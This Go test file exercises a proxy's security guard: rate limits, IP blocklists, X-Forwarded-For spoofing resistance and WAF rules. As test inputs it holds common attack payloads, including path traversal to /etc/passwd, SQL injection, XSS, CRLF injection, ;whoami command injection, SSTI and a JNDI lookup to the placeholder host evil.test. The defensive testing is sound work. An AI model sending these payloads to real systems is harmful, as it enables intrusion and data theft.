package proxy

import (
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/Mehmet8-Dev/Lambda/pkg/protocol"
)

func TestSecurityGuardWAFBlocklistAndRateLimit(t *testing.T) {
	guard := NewSecurityGuard(SecurityConfig{
		RateLimitRPS:      2,
		RateLimitBurst:    2,
		BlockedIPs:        []string{"203.0.113.0/24", "198.51.100.5"},
		BlockedUserAgents: []string{"badbot"},
		TrustProxyHeaders: false,
		EnableWAF:         true,
	})

	// Clean static request allowed
	okReq := httptest.NewRequest(http.MethodGet, "https://cdn.example.local/static/app.js?v=1", nil)
	okReq.RemoteAddr = "192.0.2.10:12345"
	if rule, code, ok := guard.Inspect(okReq); !ok {
		t.Fatalf("expected clean request allowed, got rule=%s code=%d", rule, code)
	}

	// Second request within burst allowed; third exceeds burst -> 429
	if _, _, ok := guard.Inspect(okReq); !ok {
		t.Fatal("expected second burst request allowed")
	}
	if rule, code, ok := guard.Inspect(okReq); ok || code != http.StatusTooManyRequests || rule != "rate-limit" {
		t.Fatalf("expected 429 rate-limit, got ok=%v code=%d rule=%s", ok, code, rule)
	}

	// Blocked IP via RemoteAddr
	blockedReq := httptest.NewRequest(http.MethodGet, "https://cdn.example.local/ok", nil)
	blockedReq.RemoteAddr = "203.0.113.42:9999"
	if rule, code, ok := guard.Inspect(blockedReq); ok || code != http.StatusForbidden || rule != "ip-blocklist" {
		t.Fatalf("expected ip-blocklist 403, got ok=%v code=%d rule=%s", ok, code, rule)
	}

	// WAF blocks SQLi, XSS, path traversal, sensitive paths, blocked UA
	attacks := []struct {
		target string
		ua     string
		want   string
	}{
		{"/files/%2e%2e%2fetc/passwd", "", "waf-path-traversal"},
		{"/search?q='%20OR%201=1--", "", "waf-sqli"},
		{"/search?q=%3Cscript%3Ealert(1)%3C/script%3E", "", "waf-xss"},
		{"/.env", "", "waf-sensitive-path"},
		{"/index.html", "Evil-BadBot/1.0", "waf-blocked-ua"},
	}
	for _, tc := range attacks {
		req := httptest.NewRequest(http.MethodGet, "https://cdn.example.local"+tc.target, nil)
		req.RemoteAddr = "192.0.2.99:5555"
		if tc.ua != "" {
			req.Header.Set("User-Agent", tc.ua)
		}
		rule, code, ok := guard.Inspect(req)
		if ok || code != http.StatusForbidden || rule != tc.want {
			t.Fatalf("attack %q: expected rule=%s 403, got ok=%v code=%d rule=%s", tc.target, tc.want, ok, code, rule)
		}
	}
}

func TestSecurityGuardOverridesBodyInspectionAndClusterBans(t *testing.T) {
	guard := NewSecurityGuard(SecurityConfig{
		EnableWAF: true,
	})

	// 1. Dynamic cluster IP ban blocks client immediately
	guard.SetClusterBlockedIPs([]string{"198.51.100.77"})
	banReq := httptest.NewRequest(http.MethodGet, "https://cdn.example.local/ok", nil)
	banReq.RemoteAddr = "198.51.100.77:4444"
	if res := guard.InspectWithRule(banReq, nil); res.Allowed || res.RuleID != "ip-blocklist" {
		t.Fatalf("expected dynamic IP ban block, got %+v", res)
	}

	// 2. Per-origin DisabledWAFRules + Detect mode + Body inspection + Body restoration
	rule := &protocol.OriginRule{
		Host:             "app.example.local",
		DisabledWAFRules: []string{"waf-sqli"},
		WAFInspectBody:   true,
	}
	// Disabled SQLi rule passes in query
	sqliReq := httptest.NewRequest(http.MethodGet, "https://app.example.local/search?q='%20OR%201=1--", nil)
	sqliReq.RemoteAddr = "192.0.2.15:1111"
	if res := guard.InspectWithRule(sqliReq, rule); !res.Allowed {
		t.Fatalf("expected disabled waf-sqli rule to pass, got %+v", res)
	}

	// XSS in POST body gets blocked when WAFInspectBody=true
	xssBodyReq := httptest.NewRequest(http.MethodPost, "https://app.example.local/comment", strings.NewReader("text=<script>alert(1)</script>"))
	xssBodyReq.RemoteAddr = "192.0.2.15:1112"
	if res := guard.InspectWithRule(xssBodyReq, rule); res.Allowed || res.RuleID != "waf-xss" {
		t.Fatalf("expected POST body XSS blocked, got %+v", res)
	}

	// Clean POST body is restored intact for upstream proxy
	cleanBodyReq := httptest.NewRequest(http.MethodPost, "https://app.example.local/comment", strings.NewReader("text=hello-world"))
	cleanBodyReq.RemoteAddr = "192.0.2.15:1113"
	if res := guard.InspectWithRule(cleanBodyReq, rule); !res.Allowed {
		t.Fatalf("expected clean POST allowed, got %+v", res)
	}
	restored, _ := io.ReadAll(cleanBodyReq.Body)
	if string(restored) != "text=hello-world" {
		t.Fatalf("expected intact body after WAF inspection, got %q", string(restored))
	}

	// Detect-only mode allows request but marks DetectOnly=true
	detectRule := &protocol.OriginRule{Host: "app.example.local", WAFMode: "detect"}
	detectReq := httptest.NewRequest(http.MethodGet, "https://app.example.local/?q=union%20select%201", nil)
	detectReq.RemoteAddr = "192.0.2.16:2222"
	if res := guard.InspectWithRule(detectReq, detectRule); !res.Allowed || !res.DetectOnly || res.RuleID != "waf-sqli" {
		t.Fatalf("expected detect-only allow with waf-sqli tag, got %+v", res)
	}

	// 3. ClusterRateLimitRPS divides across active edges (4 RPS across 2 edges = 2 RPS local)
	guard.SetActiveEdges(2)
	rlRule := &protocol.OriginRule{Host: "rl.example.local", ClusterRateLimitRPS: 4, RateLimitBurst: 2}
	for i := 0; i < 2; i++ {
		req := httptest.NewRequest(http.MethodGet, "https://rl.example.local/api", nil)
		req.RemoteAddr = "192.0.2.20:3333"
		if res := guard.InspectWithRule(req, rlRule); !res.Allowed {
			t.Fatalf("expected burst %d allowed, got %+v", i, res)
		}
	}
	req3 := httptest.NewRequest(http.MethodGet, "https://rl.example.local/api", nil)
	req3.RemoteAddr = "192.0.2.20:3333"
	if res := guard.InspectWithRule(req3, rlRule); res.Allowed || res.StatusCode != http.StatusTooManyRequests {
		t.Fatalf("expected 429 on 3rd cluster-scaled request, got %+v", res)
	}
}

func TestTrustedProxyRightToLeftXFFPreventsSpoofing(t *testing.T) {
	guard := NewSecurityGuard(SecurityConfig{
		BlockedIPs:        []string{"198.51.100.44"},
		TrustProxyHeaders: true,
		TrustedProxyCIDRs: []string{"10.0.0.0/8"},
	})

	// 1. Untrusted RemoteAddr cannot spoof X-Forwarded-For to bypass IP ban
	untrusted := httptest.NewRequest(http.MethodGet, "https://cdn.example.local/", nil)
	untrusted.RemoteAddr = "198.51.100.44:1234"
	untrusted.Header.Set("X-Forwarded-For", "1.2.3.4")
	if res := guard.InspectWithRule(untrusted, nil); res.Allowed || res.RuleID != "ip-blocklist" {
		t.Fatalf("expected untrusted proxy XFF spoof to still be blocked, got %+v", res)
	}

	// 2. Trusted proxy forwarding chain: client spoofed 9.9.9.9 on left, real client 198.51.100.44, proxy 10.1.2.3
	trusted := httptest.NewRequest(http.MethodGet, "https://cdn.example.local/", nil)
	trusted.RemoteAddr = "10.0.0.5:5555"
	trusted.Header.Set("X-Forwarded-For", "9.9.9.9, 198.51.100.44, 10.1.2.3")
	if res := guard.InspectWithRule(trusted, nil); res.Allowed || res.RuleID != "ip-blocklist" {
		t.Fatalf("expected right-to-left XFF to resolve real client 198.51.100.44 and block, got %+v", res)
	}

	// 3. Legitimate client behind trusted proxy passes
	clean := httptest.NewRequest(http.MethodGet, "https://cdn.example.local/", nil)
	clean.RemoteAddr = "10.0.0.5:5556"
	clean.Header.Set("X-Forwarded-For", "192.0.2.88, 10.1.2.3")
	if res := guard.InspectWithRule(clean, nil); !res.Allowed {
		t.Fatalf("expected clean client behind trusted proxy to pass, got %+v", res)
	}
}

func TestWAFEvasionNormalization(t *testing.T) {
	guard := NewSecurityGuard(SecurityConfig{EnableWAF: true})
	rule := &protocol.OriginRule{Host: "app.example.local", WAFInspectBody: true}

	evasions := []struct {
		name   string
		method string
		target string
		body   string
		want   string
	}{
		{"double encoded traversal", http.MethodGet, "/files/%252e%252e%252fetc/passwd", "", "waf-path-traversal"},
		{"sql inline comment bypass", http.MethodGet, "/items?q=1+union/**/select+password", "", "waf-sqli"},
		{"crlf injection in query", http.MethodGet, "/items?q=ok%0d%0aSet-Cookie:%20admin=1", "", "waf-crlf"},
		{"json unicode xss in body", http.MethodPost, "/api/comment", `{"html":"\u003cscript\u003ealert(1)\u003c/script\u003e"}`, "waf-xss"},
		{"pg_sleep sqli in body", http.MethodPost, "/api/login", `{"u":"x","p":"';pg_sleep(5)--"}`, "waf-sqli"},
	}

	for _, tc := range evasions {
		t.Run(tc.name, func(t *testing.T) {
			var bodyReader io.Reader
			if tc.body != "" {
				bodyReader = strings.NewReader(tc.body)
			}
			req := httptest.NewRequest(tc.method, "https://app.example.local"+tc.target, bodyReader)
			req.RemoteAddr = "192.0.2.50:1234"
			res := guard.InspectWithRule(req, rule)
			if res.Allowed || res.RuleID != tc.want {
				t.Fatalf("expected %s block, got %+v", tc.want, res)
			}
		})
	}
}

func TestRateLimiterBoundedShardedLRU(t *testing.T) {
	guard := NewSecurityGuard(SecurityConfig{
		RateLimitRPS:        10,
		RateLimitBurst:      10,
		MaxRateLimitEntries: 128, // 2 per shard across 64 shards
	})
	for i := 0; i < 1000; i++ {
		ip := "192.0.2." + string(rune('0'+(i%10)))
		_ = guard.allowIP("global|"+ip+":"+string(rune(i)), 10, 10)
	}
	if got := guard.limiterCount(); got > 128 {
		t.Fatalf("expected bounded limiter count <= 128, got %d", got)
	}
}

func TestWAFRuleEngineScoringHeadersCustomRules(t *testing.T) {
	guard := NewSecurityGuard(SecurityConfig{EnableWAF: true})

	// 1. RCE / JNDI / SSTI signatures in URI & headers.
	cases := []struct {
		name     string
		target   string
		headers  map[string]string
		wantRule string
	}{
		{name: "cmdi-uri", target: "http://app.example.com/run?cmd=x;whoami", wantRule: "waf-rce"},
		{name: "jndi-header", target: "http://app.example.com/", headers: map[string]string{"Referer": "${jndi:ldap://evil.test/a}"}, wantRule: "waf-rce"},
		{name: "ssti-uri", target: "http://app.example.com/render?name={{7*7}}", wantRule: "waf-ssti"},
		{name: "xss-cookie-header", target: "http://app.example.com/", headers: map[string]string{"Cookie": "sess=<script>alert(1)</script>"}, wantRule: "waf-xss"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			req := httptest.NewRequest(http.MethodGet, tc.target, nil)
			req.RemoteAddr = "203.0.113.50:1000"
			for k, v := range tc.headers {
				req.Header.Set(k, v)
			}
			res := guard.InspectWithRule(req, nil)
			if res.Allowed || res.RuleID != tc.wantRule {
				t.Fatalf("expected block %s, got allowed=%v rule=%q", tc.wantRule, res.Allowed, res.RuleID)
			}
		})
	}

	// 2. Anomaly scoring: scanner UA (3) + sqli-probe (3) = 6 >= default threshold (5) -> blocked.
	reqCombo := httptest.NewRequest(http.MethodGet, "http://app.example.com/items?q=select+id+from+users", nil)
	reqCombo.RemoteAddr = "203.0.113.51:1000"
	reqCombo.Header.Set("User-Agent", "sqlmap/1.8")
	if res := guard.InspectWithRule(reqCombo, nil); res.Allowed {
		t.Fatalf("expected combined anomaly score >= 5 to block")
	}

	// 3. Raising WAFScoreThreshold to 7 permits score 6, while adding a custom rule tips over threshold.
	ruleHighThresh := &protocol.OriginRule{
		Host:              "app.example.com",
		WAFScoreThreshold: 7,
	}
	if res := guard.InspectWithRule(reqCombo, ruleHighThresh); !res.Allowed {
		t.Fatalf("expected score 6 allowed when WAFScoreThreshold=7, got rule=%q", res.RuleID)
	}

	ruleCustom := &protocol.OriginRule{
		Host:              "app.example.com",
		WAFScoreThreshold: 7,
		CustomWAFRules: []protocol.WAFRule{
			{ID: "custom-admin-header", Targets: []string{"headers"}, Pattern: `(?i)x-bypass:\s*true`, Score: 2},
		},
	}
	reqCombo.Header.Set("Referer", "x-bypass: true")
	if res := guard.InspectWithRule(reqCombo, ruleCustom); res.Allowed || res.RuleID == "" {
		t.Fatalf("expected custom rule to trigger block, got %+v", res)
	}

	// 4. Clean request passes cleanly.
	reqClean := httptest.NewRequest(http.MethodGet, "http://app.example.com/products?id=42&sort=asc", nil)
	reqClean.RemoteAddr = "203.0.113.52:1000"
	reqClean.Header.Set("User-Agent", "Mozilla/5.0")
	reqClean.Header.Set("Cookie", "theme=dark")
	if res := guard.InspectWithRule(reqClean, ruleCustom); !res.Allowed {
		t.Fatalf("expected clean request allowed, got rule=%q", res.RuleID)
	}
}
